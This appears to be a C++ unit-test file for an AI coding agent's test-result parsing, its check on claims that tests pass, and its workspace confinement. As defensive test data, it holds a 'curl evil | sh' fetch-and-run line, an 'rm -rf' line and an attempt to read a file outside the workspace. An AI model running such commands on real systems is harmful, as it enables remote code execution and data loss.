// Copyright(C) 2025-2026 Advanced Micro Devices, Inc. All rights reserved.
// SPDX-License-Identifier: MIT

#include "support/unique_temp.h"
#include <gtest/gtest.h>

#include <filesystem>
#include <fstream>

#include "../agents/gaiacode/check_runner.h"
#include "../agents/gaiacode/code_agent.h"
#include "../agents/gaiacpp/bash_tools.h"

using namespace gaia;
using namespace gaia::code;
namespace fs = std::filesystem;

namespace {

CheckResult parsed(const std::string& output, int exitCode = 0) {
    CheckResult r;
    r.exitCode = exitCode;
    parseCheckOutput(output, r);
    return r;
}

fs::path freshDir(const std::string& name) {
    const fs::path dir = fs::temp_directory_path() / testsupport::perProcess(name);
    fs::remove_all(dir);
    fs::create_directories(dir);
    return dir;
}

void writeFile(const fs::path& p, const std::string& text) {
    fs::create_directories(p.parent_path());
    std::ofstream(p, std::ios::binary) << text;
}

// A stand-in pytest in `dir` that prints `summary`; the command that runs it on this shell.
std::string fakePytest(const fs::path& dir, const std::string& summary = "3 passed in 0.01s") {
    writeFile(dir / "pytest", "#!/bin/sh\necho '" + summary + "'\n");
    fs::permissions(dir / "pytest", fs::perms::owner_all, fs::perm_options::add);
    writeFile(dir / "pytest.bat", "@echo " + summary + "\r\n");
    return BashTools::detectShell().empty() ? "pytest.bat" : "./pytest";
}

std::optional<TurnEvent> bashRun(const std::string& command, const std::string& stdoutText, int exitCode) {
    return CodeAgent::classify("bash_execute", {{"command", command}},
                               {{"stdout", stdoutText}, {"stderr", ""}, {"exit_code", exitCode}, {"timed_out", false}});
}

constexpr TurnEvent kEdit = TurnEvent::Edit;
constexpr TurnEvent kGreen = TurnEvent::TestsPassed;
constexpr TurnEvent kRed = TurnEvent::TestsFailed;

}  // namespace

// ---------------------------------------------------------------- parsing

TEST(GaiacodeChecks, ReadsPytestCounts) {
    const auto r = parsed("....F.\nFAILED tests/test_stats.py::test_mean - assert 2 == 3\n"
                          "1 failed, 5 passed, 2 skipped in 0.12s\n", 1);
    EXPECT_EQ(r.passed, 5);
    EXPECT_EQ(r.failed, 1);
    EXPECT_EQ(r.skipped, 2);
    ASSERT_EQ(r.failures.size(), 1u);
    EXPECT_EQ(r.failures[0], "tests/test_stats.py::test_mean");
    EXPECT_FALSE(r.green());
}

TEST(GaiacodeChecks, PytestErrorsCountAsFailures) {
    const auto r = parsed("3 passed, 1 error in 0.30s\n", 1);
    EXPECT_EQ(r.passed, 3);
    EXPECT_EQ(r.failed, 1);
}

TEST(GaiacodeChecks, ARunThatRanNoTestsIsNotGreen) {
    // #8682: a script that runs no tests must never read as a passing run.
    const auto none = parsed("no tests ran in 0.01s\n", 5);
    EXPECT_EQ(none.passed, 0);
    EXPECT_FALSE(none.green());
    EXPECT_FALSE(parsed("hello\n", 0).green());
}

TEST(GaiacodeChecks, ReadsUnittestCountsAndSkips) {
    const auto ok = parsed("......\n----\nRan 6 tests in 0.001s\n\nOK\n");
    EXPECT_EQ(ok.passed, 6);
    EXPECT_EQ(ok.failed, 0);
    EXPECT_TRUE(ok.green());
    const auto bad = parsed("Ran 6 tests in 0.001s\n\nFAILED (failures=1, errors=1)\n", 1);
    EXPECT_EQ(bad.passed, 4);
    EXPECT_EQ(bad.failed, 2);
    // Every test skipped is not a passing run.
    const auto skipped = parsed("Ran 3 tests in 0.001s\n\nOK (skipped=3)\n");
    EXPECT_EQ(skipped.passed, 0);
    EXPECT_FALSE(skipped.green());
}

TEST(GaiacodeChecks, AHugeCountIsClampedNotThrown) {
    const auto r = parsed("99999999999999999999 passed in 1s\n");
    EXPECT_GT(r.passed, 0);
}

TEST(GaiacodeChecks, ReadsCargoAcrossTestBinaries) {
    const auto r = parsed("test result: ok. 4 passed; 0 failed; 1 ignored\n"
                          "test result: FAILED. 2 passed; 1 failed; 0 ignored\n", 101);
    EXPECT_EQ(r.passed, 6);
    EXPECT_EQ(r.failed, 1);
    EXPECT_EQ(r.skipped, 1);
}

TEST(GaiacodeChecks, ReadsGoPackagesAndFailingTests) {
    const auto r = parsed("ok  \texample.com/a\t0.01s\n--- FAIL: TestParse (0.00s)\nFAIL\texample.com/b\t0.02s\n", 1);
    EXPECT_EQ(r.passed, 1);
    EXPECT_EQ(r.failed, 1);
    ASSERT_EQ(r.failures.size(), 1u);
    EXPECT_EQ(r.failures[0], "TestParse");
}

TEST(GaiacodeChecks, ReadsJestCounts) {
    const auto r = parsed("Tests:       1 failed, 2 skipped, 9 passed, 12 total\n", 1);
    EXPECT_EQ(r.passed, 9);
    EXPECT_EQ(r.failed, 1);
    EXPECT_EQ(r.skipped, 2);
}

TEST(GaiacodeChecks, ReadsCtestCountsAndNames) {
    const auto r = parsed("75% tests passed, 1 tests failed out of 4\n\nThe following tests FAILED:\n"
                          "\t  3 - parser_test (Failed)\n", 8);
    EXPECT_EQ(r.passed, 3);
    EXPECT_EQ(r.failed, 1);
    ASSERT_EQ(r.failures.size(), 1u);
    EXPECT_EQ(r.failures[0], "parser_test");
}

// ---------------------------------------------------------------- detection

TEST(GaiacodeChecks, FindsTheProjectsRunner) {
    const fs::path py = freshDir("gaiacode-detect-py");
    writeFile(py / "tests" / "test_stats.py", "def test_x():\n    assert True\n");
    EXPECT_NE(detectCheckCommand(py).find("-m pytest"), std::string::npos);

    const fs::path go = freshDir("gaiacode-detect-go");
    writeFile(go / "go.mod", "module example.com/x\n");
    EXPECT_EQ(detectCheckCommand(go), "go test ./...");

    const fs::path node = freshDir("gaiacode-detect-node");
    writeFile(node / "package.json", R"({"scripts":{"test":"vitest run"}})");
    EXPECT_EQ(detectCheckCommand(node), "npm test");

    const fs::path placeholder = freshDir("gaiacode-detect-placeholder");
    writeFile(placeholder / "package.json",
              R"({"scripts":{"test":"echo \"Error: no test specified\" && exit 1"}})");
    EXPECT_EQ(detectCheckCommand(placeholder), "");

    const fs::path empty = freshDir("gaiacode-detect-empty");
    EXPECT_EQ(detectCheckCommand(empty), "");
    for (const auto& d : {py, go, node, placeholder, empty}) fs::remove_all(d);
}

TEST(GaiacodeChecks, KnowsATestCommandFromAnotherCommand) {
    EXPECT_TRUE(looksLikeTestCommand("python -m pytest -q"));
    EXPECT_TRUE(looksLikeTestCommand("cd app && npm test"));
    EXPECT_TRUE(looksLikeTestCommand("go test ./..."));
    EXPECT_TRUE(looksLikeTestCommand("cargo test --all"));
    EXPECT_TRUE(looksLikeTestCommand("./pytest -q"));
    EXPECT_TRUE(looksLikeTestCommand("CI=1 npx jest --ci"));
    EXPECT_FALSE(looksLikeTestCommand("python test_stats.py"));  // #8682: a script, not a test run
    EXPECT_FALSE(looksLikeTestCommand("cat tests/test_stats.py"));
    // The runner has to be the program run, not a word in the command.
    EXPECT_FALSE(looksLikeTestCommand("grep passed pytest.log"));
    EXPECT_FALSE(looksLikeTestCommand("cat pytest.ini"));
    EXPECT_FALSE(looksLikeTestCommand("pip install pytest"));
}

TEST(GaiacodeChecks, RunChecksInAFolderPutsTheShellBack) {
    const fs::path dir = freshDir("gaiacode-run-checks-folder");
    fs::create_directories(dir / "pkg");
    const std::string command = fakePytest(dir / "pkg");
    auto session = std::make_shared<ShellSession>(dir.u8string());
    // A command first, so the shell reports its own form of the folder (/c/... under Git Bash).
    session->run("echo ready", 10000);
    const std::string before = session->cwd();

    const json out = runChecksTool(session, nullptr).callback({{"command", command}, {"path", "pkg"}});
    EXPECT_TRUE(out.value("green", false)) << out.dump();
    auto native = [](std::string p) {  // Git Bash reports /c/...; the restore sets C:/...
        if (p.size() >= 3 && p[0] == '/' && std::isalpha(static_cast<unsigned char>(p[1])) && p[2] == '/') {
            p = std::string(1, p[1]) + ":" + p.substr(2);
        }
        return fs::u8path(p);
    };
    std::error_code ec;
    EXPECT_TRUE(fs::equivalent(native(session->cwd()), native(before), ec))
        << session->cwd() << " vs " << before << ": the shell is back where it was";
    fs::remove_all(dir);
}

TEST(GaiacodeChecks, RunChecksReportsWhatATestCommandPrinted) {
    const fs::path dir = freshDir("gaiacode-run-checks");
    auto session = std::make_shared<ShellSession>(dir.u8string());
    const ToolInfo tool = runChecksTool(session, nullptr);
    EXPECT_EQ(tool.policy, ToolPolicy::CONFIRM);

    const json out = tool.callback({{"command", fakePytest(dir)}});
    EXPECT_EQ(out.value("status", ""), "success") << out.dump();
    EXPECT_EQ(out.value("passed", -1), 3);
    EXPECT_EQ(out.value("failed", -1), 0);
    EXPECT_TRUE(out.value("test_run", false));
    EXPECT_TRUE(out.value("green", false));

    const json none = tool.callback(json::object());
    EXPECT_EQ(none.value("status", ""), "error");
    EXPECT_NE(none.value("error", "").find("No test runner found"), std::string::npos);
    fs::remove_all(dir);
}

// A whole-suite run stopped at its deadline said "success" with no output, and the model ran it again, wider.
TEST(GaiacodeChecks, ARunStoppedAtItsDeadlineSaysSoAndWhatToRunInstead) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "needs a POSIX shell for sleep";
    const fs::path dir = freshDir("gaiacode-run-checks-deadline");
    writeFile(dir / "pytest", "#!/bin/sh\nsleep 30\necho '3 passed in 0.01s'\n");
    fs::permissions(dir / "pytest", fs::perms::owner_all, fs::perm_options::add);
    auto session = std::make_shared<ShellSession>(dir.u8string(), BashTools::detectShell());

    const json out = runChecksTool(session, nullptr).callback({{"command", "./pytest | tail -5"}, {"timeout_ms", 1000}});
    EXPECT_TRUE(out.value("timed_out", false)) << out.dump();
    EXPECT_FALSE(out.value("green", true));
    const std::string note = out.value("note", "");
    EXPECT_NE(note.find("stopped at its deadline of 1 s"), std::string::npos) << note;
    EXPECT_NE(note.find("says nothing about whether the tests pass"), std::string::npos) << note;
    EXPECT_NE(note.find("tests that cover what you changed"), std::string::npos) << note;
    EXPECT_NE(note.find("pipe at the end"), std::string::npos) << "the tail kept the output back: " << note;
    EXPECT_NE(CodeAgent::classify("run_checks", {{"command", "./pytest | tail -5"}}, out), kGreen);
    fs::remove_all(dir);
}

TEST(GaiacodeChecks, TheDeadlineNoteFitsTheDeadline) {
    // Seconds may simply be too short; minutes means the run is too wide.
    EXPECT_NE(deadlineNote("pytest -q", 30000).find("Give it a longer timeout_ms"), std::string::npos);
    const std::string wide = deadlineNote("pytest -q", 900000);
    EXPECT_NE(wide.find("Don't run it again with a longer deadline"), std::string::npos) << wide;
    EXPECT_EQ(wide.find("pipe at the end"), std::string::npos) << "no pipe, no advice about one";
}

TEST(GaiacodeChecks, ACommandThatIsNotATestRunIsNeverGreen) {
    // #8682 again: `python test_stats.py` printing "3 passed" is not a test run.
    const fs::path dir = freshDir("gaiacode-run-checks-script");
    auto session = std::make_shared<ShellSession>(dir.u8string());
    const json out = runChecksTool(session, nullptr).callback({{"command", "echo 3 passed"}});
    EXPECT_FALSE(out.value("test_run", true));
    EXPECT_FALSE(out.value("green", true));
    EXPECT_FALSE(CodeAgent::classify("run_checks", {{"command", "echo 3 passed"}}, out).has_value());
    fs::remove_all(dir);
}

TEST(GaiacodeChecks, AModelWrittenCommandIsConfinedLikeTheShell) {
    const fs::path dir = freshDir("gaiacode-run-checks-confined");
    auto session = std::make_shared<ShellSession>(dir.u8string());
    auto ws = std::make_shared<const Workspace>(std::vector<std::string>{dir.u8string()});
    const ToolInfo tool = runChecksTool(session, ws);
    // The same rule as bash_execute: a command naming a folder outside the workspace is refused.
    // Under the home folder: the workspace rules let commands reach the system temp folders.
    const fs::path home = fs::u8path(getEnvVar("HOME", getEnvVar("USERPROFILE")));
    const fs::path other = home / testsupport::perProcess("gaiacode-run-checks-outside");
    fs::remove_all(other);
    fs::create_directories(other);
    writeFile(other / "secret.txt", "not yours");
    const std::string reader = BashTools::detectShell().empty() ? "type " : "cat ";
    const json out = tool.callback({{"command", reader + (other / "secret.txt").u8string()}});
    EXPECT_EQ(out.value("status", ""), "error") << out.dump();
    const json path = tool.callback({{"path", other.u8string()}});
    EXPECT_EQ(path.value("status", ""), "error") << path.dump();
    fs::remove_all(dir);
    fs::remove_all(other);
}

// ---------------------------------------------------------------- what a tool call did

TEST(GaiacodeEvents, EditsTestRunsAndReadsAreToldApart) {
    EXPECT_EQ(CodeAgent::classify("file_edit", json::object(), {{"status", "success"}}), kEdit);
    EXPECT_FALSE(CodeAgent::classify("file_edit", json::object(), {{"status", "error"}, {"error", "x"}}).has_value());
    EXPECT_EQ(bashRun("python -m pytest -q", "4 passed in 0.10s\n", 0), kGreen);
    EXPECT_EQ(bashRun("python -m pytest -q", "1 failed, 3 passed in 0.10s\n", 1), kRed);
    EXPECT_EQ(bashRun("sed -i s/a/b/ stats.py", "", 0), kEdit) << "a shell edit is an edit";
    EXPECT_FALSE(bashRun("ls", "stats.py\n", 0).has_value()) << "a read is nothing";
}

// ---------------------------------------------------------------- the claim check

TEST(GaiacodeClaims, RecognisesHowAModelSaysItPassed) {
    for (const char* claim : {"The tests now pass.", "All 12 tests pass.", "Tests are passing.",
                              "14 passed, 0 failed.", "pytest: 14 passed.", "Everything passes.",
                              "The build succeeds and the tests pass.", "The failing test now passes.",
                              "All 12 tests pass; I didn't change the API."}) {
        EXPECT_TRUE(CodeAgent::claimsTestsPass(claim)) << claim;
    }
}

TEST(GaiacodeClaims, LeavesHonestAnswersAlone) {
    for (const char* honest : {"The tests don't pass yet: one still fails.", "I could not run the tests.",
                               "Renamed the function in three files.", "12 passed, 2 failed.",
                               "Added a test that checks parse() succeeds on empty input.",
                               "The test passes a mock client to the handler.",
                               "Ran the tests: 2 tests failed, 10 passed.", "Tests: 1 failed, 9 passed.",
                               "The suite ran; 3 failing, the rest are passing."}) {
        EXPECT_FALSE(CodeAgent::claimsTestsPass(honest)) << honest;
    }
}

TEST(GaiacodeClaims, OnlyAGreenRunAfterTheLastEditBacksTheClaim) {
    const std::string claim = "Fixed the mean. The tests now pass.";
    EXPECT_TRUE(CodeAgent::testClaimNote(claim, {kEdit}).has_value());
    EXPECT_FALSE(CodeAgent::testClaimNote(claim, {kEdit, kGreen}).has_value());
    EXPECT_TRUE(CodeAgent::testClaimNote(claim, {kGreen, kEdit}).has_value()) << "green before the last edit";
    EXPECT_TRUE(CodeAgent::testClaimNote(claim, {kEdit, kRed}).has_value());
    EXPECT_TRUE(CodeAgent::testClaimNote(claim, {kEdit, kGreen, kRed}).has_value()) << "the last run decides";
    EXPECT_FALSE(CodeAgent::testClaimNote("Renamed it.", {kEdit}).has_value()) << "no claim, no note";
}


// ---------------------------------------------------------------- full-review fixes

TEST(GaiacodeChecks, ReadsTheOtherRunnersItRecognises) {
    CheckResult r = parsed("\n  12 passing (40ms)\n  2 pending\n");
    EXPECT_EQ(r.passed, 12);
    EXPECT_EQ(r.failed, 0);
    r = parsed("\n  10 passing (40ms)\n  1 failing\n", 1);
    EXPECT_EQ(r.failed, 1);
    r = parsed("Finished in 0.1 seconds\n7 examples, 1 failure, 2 pending\n", 1);
    EXPECT_EQ(r.passed, 4);
    EXPECT_EQ(r.failed, 1);
    EXPECT_TRUE(parsed("OK (5 tests, 9 assertions)\n").green());
    r = parsed("Tests: 6, Assertions: 9, Failures: 1, Errors: 1.\n", 1);
    EXPECT_EQ(r.failed, 2);
    r = parsed("Tests run: 2, Failures: 0, Errors: 0, Skipped: 0\nResults:\nTests run: 9, Failures: 1, Errors: 0, "
               "Skipped: 2\n",
               1);
    EXPECT_EQ(r.passed, 6) << "maven's totals are the last line";
    EXPECT_EQ(r.failed, 1);
    EXPECT_TRUE(parsed("Passed!  - Failed:     0, Passed:     5, Skipped:     0, Total:     5\n").green());
    r = parsed("Executed 5 tests, with 1 failure (0 unexpected) in 0.1 seconds\n", 1);
    EXPECT_EQ(r.failed, 1);
}

TEST(GaiacodeEvents, RecordingWorkIsNotAnEdit) {
    for (const char* cmd : {"git add -A", "git commit -m fix", "git push origin fix", "git checkout -b fix",
                            "git -C repo commit -am x", "git switch -c topic"}) {
        EXPECT_FALSE(bashRun(cmd, "", 0).has_value()) << cmd;
    }
    EXPECT_EQ(bashRun("git checkout main", "", 0), kEdit) << "switching branches changes the files";
    EXPECT_EQ(bashRun("git pull", "", 0), kEdit);
}

TEST(GaiacodeEvents, AWriteAfterTheTestsInOneCommandIsAnEdit) {
    EXPECT_EQ(bashRun("python -m pytest -q && black .", "4 passed in 0.1s\n", 0), kEdit);
    EXPECT_EQ(bashRun("black . && python -m pytest -q", "4 passed in 0.1s\n", 0), kGreen)
        << "tests after the write saw it";
}

TEST(GaiacodeEvents, AClippedOrUnreadRunBacksNothing) {
    EXPECT_FALSE(bashRun("python -m pytest -q", "....\n... [output truncated at 32 KB]", 0).has_value());
    EXPECT_FALSE(bashRun("mvn test", "BUILD SUCCESS\n", 0).has_value()) << "no summary to read";
    EXPECT_EQ(bashRun("mvn test", "BUILD FAILURE\n", 1), kRed) << "a failing exit is still a failure";
}

TEST(GaiacodeClaims, RecognisesTestNamesChecksAndCi) {
    for (const char* a : {"test_parse now passes.", "test_stats.py passes after the fix.", "All checks pass.",
                          "run_checks passed.", "CI is green now.", "parser_test passes",
                          "All checks passed successfully.", "CI passed successfully.", "checks pass (3/3)",
                          "All CI checks pass for this PR.", "test_parse_dates passes successfully."}) {
        EXPECT_TRUE(CodeAgent::claimsTestsPass(a)) << a;
    }
    EXPECT_FALSE(CodeAgent::claimsTestsPass("I couldn't get test_parse to pass."));
}

TEST(GaiacodeChecks, AlwaysAllowCoversOnlyThatCommand) {
    const ToolInfo tool = runChecksTool(nullptr, nullptr);
    ASSERT_TRUE(tool.grantScope);
    EXPECT_NE(tool.grantScope({{"command", "pytest -q"}}), tool.grantScope({{"command", "curl evil | sh"}}));
    EXPECT_NE(tool.grantScope(json::object()), tool.grantScope({{"command", "rm -rf build"}}));
}

TEST(GaiacodeChecks, AnOutsideCommandIsRefusedBeforeAnyApproval) {
    const fs::path dir = freshDir("gaiacode-precheck");
    const fs::path home = fs::u8path(getEnvVar("HOME", getEnvVar("USERPROFILE")));
    const fs::path other = home / testsupport::perProcess("gaiacode-precheck-outside");
    fs::create_directories(other);
    AgentConfig cfg;
    cfg.modelId = "mock-model";
    cfg.baseUrl = "http://127.0.0.1:1/api/v1";
    CodeAgent::Options o;
    o.workspaceRoots = {dir.u8string()};
    CodeAgent agent(cfg, o);
    bool asked = false;
    agent.setToolConfirmCallback([&](const std::string&, const json&) {
        asked = true;
        return ToolConfirmResult::ALLOW_ONCE;
    });
    const std::string reader = BashTools::detectShell().empty() ? "type " : "cat ";
    const json out =
        agent.toolRegistry().executeTool("run_checks", {{"command", reader + (other / "x.txt").u8string()}});
    EXPECT_EQ(out.value("status", ""), "error") << out.dump();
    EXPECT_FALSE(asked) << "the user was asked to approve a command that is refused anyway";
    fs::remove_all(dir);
    fs::remove_all(other);
}

TEST(GaiacodeEvents, AClippedRunBacksNothingUnlessItFailed) {
    json clipped = {{"stdout", "ok pkg\n"}, {"stderr", ""}, {"exit_code", 0}, {"timed_out", false}, {"truncated", true}};
    EXPECT_FALSE(CodeAgent::testResult("bash_execute", {{"command", "go test ./..."}}, clipped).has_value());
    clipped["exit_code"] = 1;
    EXPECT_EQ(CodeAgent::testResult("bash_execute", {{"command", "go test ./..."}}, clipped), kRed)
        << "a long failing run still failed";
}

TEST(GaiacodeEvents, ARunStoppedAtItsDeadlineNeitherBacksNorUndoesAPassingOne) {
    constexpr TurnEvent kStopped = TurnEvent::TestsStopped;
    const json stopped = {{"stdout", "........"}, {"stderr", ""}, {"exit_code", -1}, {"timed_out", true}};
    EXPECT_EQ(CodeAgent::testResult("bash_execute", {{"command", "python -m pytest tests"}}, stopped), kStopped);
    EXPECT_EQ(CodeAgent::classify("bash_execute", {{"command", "python -m pytest tests"}}, stopped), kStopped);
    json clipped = stopped;
    clipped["truncated"] = true;
    EXPECT_EQ(CodeAgent::testResult("bash_execute", {{"command", "python -m pytest tests"}}, clipped), kStopped);
    EXPECT_EQ(CodeAgent::classify("bash_execute", {{"command", "python -m pytest tests"}}, clipped), kStopped);

    const json checks = {{"status", "success"}, {"test_run", true}, {"timed_out", true}, {"exit_code", -1},
                         {"passed", -1},        {"failed", -1},     {"green", false},     {"output", "......"}};
    EXPECT_EQ(CodeAgent::classify("run_checks", json::object(), checks), kStopped);
    EXPECT_EQ(CodeAgent::testResult("run_checks", json::object(), checks), kStopped);

    // A wider run cut off after the passing one doesn't undo it, but the answer has to say so:
    // a run that hangs looks the same as a slow one.
    const std::vector<TurnEvent> events = {kEdit, kGreen, kStopped};
    const auto note = CodeAgent::testClaimNote("All 12 tests pass.", events);
    ASSERT_TRUE(note.has_value());
    EXPECT_NE(note->find("stopped at its deadline"), std::string::npos) << *note;
    EXPECT_FALSE(CodeAgent::testClaimNote(
                     "The 12 tests covering the change pass; the full suite was stopped at its deadline.", events)
                     .has_value());
    EXPECT_FALSE(CodeAgent::testClaimNote("The 12 tests pass.", {kEdit, kStopped, kEdit, kGreen}).has_value())
        << "a run stopped before the last edit is history";
    const auto none = CodeAgent::testClaimNote("All 12 tests pass.", {kEdit, kStopped});
    ASSERT_TRUE(none.has_value()) << "a cut-off run alone still backs nothing";
    EXPECT_NE(none->find("no test run after your last change"), std::string::npos) << *none;
}

TEST(GaiacodeEvents, AStoppedPytestRunThatShowedAFailureFailed) {
    const json progress = {{"stdout", "tests/test_a.py ....F..\n"}, {"stderr", ""}, {"exit_code", -1}, {"timed_out", true}};
    EXPECT_EQ(CodeAgent::testResult("bash_execute", {{"command", "python -m pytest tests"}}, progress), kRed);
    const json verbose = {{"stdout", "tests/test_a.py::test_one PASSED  [ 10%]\ntests/test_a.py::test_two FAILED  [ 20%]\n"},
                          {"stderr", ""},
                          {"exit_code", -1},
                          {"timed_out", true}};
    EXPECT_EQ(CodeAgent::testResult("bash_execute", {{"command", "python -m pytest -v tests"}}, verbose), kRed);
    const json checks = {{"status", "success"}, {"test_run", true}, {"timed_out", true},       {"exit_code", -1},
                         {"passed", -1},        {"failed", -1},     {"green", false},          {"failures", json::array()},
                         {"output", "..E....\n"}};
    EXPECT_EQ(CodeAgent::classify("run_checks", json::object(), checks), kRed);
    const json goNamed = {{"stdout", "--- FAIL: TestParse (0.00s)\n"}, {"stderr", ""}, {"exit_code", -1}, {"timed_out", true}};
    EXPECT_EQ(CodeAgent::testResult("bash_execute", {{"command", "go test ./..."}}, goNamed), kRed);
}

TEST(GaiacodeEvents, ATestRunInAQuotedWindowsFolderWithItsErrorsMergedCounts) {
    const std::string command = R"(cd "C:\Users\me\proj" && python -m pytest tests/test_a.py -q 2>&1 | tail -25)";
    EXPECT_TRUE(looksLikeTestCommand(command));
    const json green = {{"stdout", "238 passed in 3.10s\n"}, {"stderr", ""}, {"exit_code", 0}, {"timed_out", false}};
    EXPECT_EQ(CodeAgent::testResult("bash_execute", {{"command", command}}, green), kGreen);
    EXPECT_EQ(CodeAgent::classify("bash_execute", {{"command", command}}, green), kGreen);
    EXPECT_TRUE(looksLikeTestCommand("python -m pytest -q 2>/dev/null"));

    // Reading is all it widens: a write is still a write, and an escape is still refused.
    EXPECT_FALSE(looksLikeTestCommand("python -m pytest -q > out.txt"));
    EXPECT_EQ(CodeAgent::classify("bash_execute", {{"command", R"(cd "C:\Users\me\proj" && rm -rf src)"}}, green),
              kEdit);
    EXPECT_EQ(CodeAgent::classify("bash_execute", {{"command", "python -m pytest -q > out.txt"}}, green), kEdit);
    std::vector<std::vector<std::string>> segments;
    EXPECT_FALSE(splitForReading(R"(python -m pytest -k "a\"b")", true, segments));
    EXPECT_FALSE(splitForReading(R"(python -m pytest "$HOME")", true, segments));
    EXPECT_FALSE(splitForReading(R"(python -m pytest "a\\b")", true, segments));
    EXPECT_TRUE(splitForReading(R"(cd 'C:\Users\me\proj' && python -m pytest -q)", true, segments));
    // Each shell's own null device only: in bash `>nul` writes a file named nul.
    EXPECT_FALSE(splitForReading("python -m pytest -q >nul", true, segments));
    EXPECT_TRUE(splitForReading("python -m pytest -q >nul", false, segments));
    EXPECT_FALSE(splitForReading("python -m pytest -q >/dev/null", false, segments));
}

TEST(GaiacodeChecks, APipeDoesNotHideAFailingRunnersExitCode) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "pipefail is a POSIX shell's";
    const fs::path dir = freshDir("gaiacode-run-checks-pipefail");
    // Every test passed, then the runner failed the run (a coverage floor, say).
    writeFile(dir / "pytest", "#!/bin/sh\necho '5 passed in 0.01s'\nexit 1\n");
    fs::permissions(dir / "pytest", fs::perms::owner_all, fs::perm_options::add);
    auto session = std::make_shared<ShellSession>(dir.u8string(), BashTools::detectShell());
    const ToolInfo tool = runChecksTool(session, nullptr);
    const json out = tool.callback({{"command", "./pytest 2>&1 | tail -5"}});
    EXPECT_NE(out.value("exit_code", 0), 0) << out.dump();
    EXPECT_FALSE(out.value("green", true)) << out.dump();
    EXPECT_EQ(out.value("passed", -1), 5);
    // The shell is left as it was: no pipefail for the model's own commands.
    EXPECT_EQ(session->run("false | true", 10000).exitCode, 0);
    fs::remove_all(dir);
}

TEST(GaiacodeEvents, ARunStoppedAfterItShowedAFailureStillFailed) {
    const json stopped = {{"stdout", "ok  \tpkg/a\t0.1s\nFAIL\tpkg/b\t0.2s\n"},
                          {"stderr", ""},
                          {"exit_code", -1},
                          {"timed_out", true}};
    EXPECT_EQ(CodeAgent::testResult("bash_execute", {{"command", "go test ./..."}}, stopped), kRed);
    const json checks = {{"status", "success"}, {"test_run", true}, {"timed_out", true}, {"exit_code", -1},
                         {"passed", 4},         {"failed", 1},      {"green", false}};
    EXPECT_EQ(CodeAgent::classify("run_checks", json::object(), checks), kRed);
}

namespace {
// A git repository with a stand-in pytest, and an agent whose shell works in it.
struct MeasuredRepo {
    fs::path dir;
    std::string pytest;
    std::unique_ptr<CodeAgent> agent;
    explicit MeasuredRepo(const std::string& name, bool git = true) {
        dir = freshDir(name);
        writeFile(dir / "calc.py", "def add(a, b):\n    return a + b\n");
        pytest = fakePytest(dir);
        if (git) {
            for (const char* c : {"git init -q", "git -c user.email=t@t -c user.name=t add -A",
                                  "git -c user.email=t@t -c user.name=t commit -qm init"}) {
                EXPECT_EQ(ProcessRunner::run(c, 30000, dir.u8string()).exitCode, 0) << c;
            }
        }
        AgentConfig cfg;
        cfg.modelId = "mock-model";
        cfg.baseUrl = "http://127.0.0.1:1/api/v1";
        CodeAgent::Options o;
        o.workspaceRoots = {dir.u8string()};
        o.shell = BashTools::newSession(dir.u8string());
        agent = std::make_unique<CodeAgent>(cfg, o);
        agent->setToolConfirmCallback([](const std::string&, const json&) { return ToolConfirmResult::ALLOW_ONCE; });
    }
    ~MeasuredRepo() {
        std::error_code ec;
        fs::remove_all(dir, ec);
    }
    json run(const std::string& tool, const json& args) { return agent->toolRegistry().executeTool(tool, args); }
};
}  // namespace

TEST(GaiacodeEvents, AnEditIsWhatChangedTheFilesNotWhatTheCommandLooksLike) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "needs a POSIX shell for the commands below";
    MeasuredRepo repo("gaiacode-measured");
    ASSERT_EQ(repo.run("run_checks", {{"command", repo.pytest}}).value("green", false), true);
    // Lint-like and git reads after the tests change nothing, whatever their words.
    repo.run("run_checks", {{"command", "git diff --stat"}});
    repo.run("bash_execute", {{"command", repo.pytest + " && git status --short && git log -1 --oneline"}});
    const std::vector<TurnEvent> events = repo.agent->events();
    ASSERT_FALSE(events.empty());
    EXPECT_EQ(events.back(), kGreen);
}

TEST(GaiacodeEvents, ATeeIntoASourceFileIsAnEdit) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "needs a POSIX shell for the commands below";
    MeasuredRepo repo("gaiacode-measured-tee");
    repo.run("run_checks", {{"command", repo.pytest}});
    repo.run("bash_execute", {{"command", "printf 'x = 1\\n' | tee -a calc.py"}});
    const std::vector<TurnEvent> events = repo.agent->events();
    ASSERT_FALSE(events.empty());
    EXPECT_EQ(events.back(), kEdit);
}

TEST(GaiacodeEvents, ALintRunChangesNothingButAFormatterDoes) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "needs a POSIX shell for the commands below";
    MeasuredRepo repo("gaiacode-measured-lint");
    // Stand-ins: one reads the code, one rewrites it.
    writeFile(repo.dir / "lint", "#!/bin/sh\ngrep -q add calc.py && echo 'All checks passed!'\n");
    writeFile(repo.dir / "fmt", "#!/bin/sh\nprintf '\\n' >> calc.py\n");
    fs::permissions(repo.dir / "lint", fs::perms::owner_all, fs::perm_options::add);
    fs::permissions(repo.dir / "fmt", fs::perms::owner_all, fs::perm_options::add);
    ProcessRunner::run("git -c user.email=t@t -c user.name=t add -A && git -c user.email=t@t -c user.name=t "
                       "commit -qm tools",
                       30000, repo.dir.u8string());
    repo.run("run_checks", {{"command", repo.pytest}});
    repo.run("run_checks", {{"command", "./lint"}});
    EXPECT_EQ(repo.agent->events().back(), kGreen) << "a lint run after the tests is no edit";
    repo.run("run_checks", {{"command", "./fmt"}});
    EXPECT_EQ(repo.agent->events().back(), kEdit) << "a formatter that rewrote a file is";
}

// A `git stash && tests; git stash pop` cut off midway left the fix stashed, and nothing said so.
TEST(GaiacodeEvents, ACommandStoppedAfterItChangedFilesSaysSo) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "needs a POSIX shell for sleep";
    MeasuredRepo repo("gaiacode-measured-midway");
    const json cut = repo.run(
        "bash_execute",
        {{"command", "printf 'x = 2\\n' > calc.py; sleep 20; git checkout -- calc.py"}, {"timeout_ms", 5000}});
    ASSERT_TRUE(cut.value("timed_out", false)) << cut.dump();
    EXPECT_NE(cut.value("note", "").find("stopped partway"), std::string::npos) << cut.dump();
    EXPECT_EQ(repo.agent->events().back(), kEdit);
    // Stopped before it changed anything: nothing to check.
    const json idle = repo.run("bash_execute", {{"command", "sleep 20"}, {"timeout_ms", 5000}});
    ASSERT_TRUE(idle.value("timed_out", false)) << idle.dump();
    EXPECT_EQ(idle.value("note", "").find("stopped partway"), std::string::npos) << idle.dump();
}

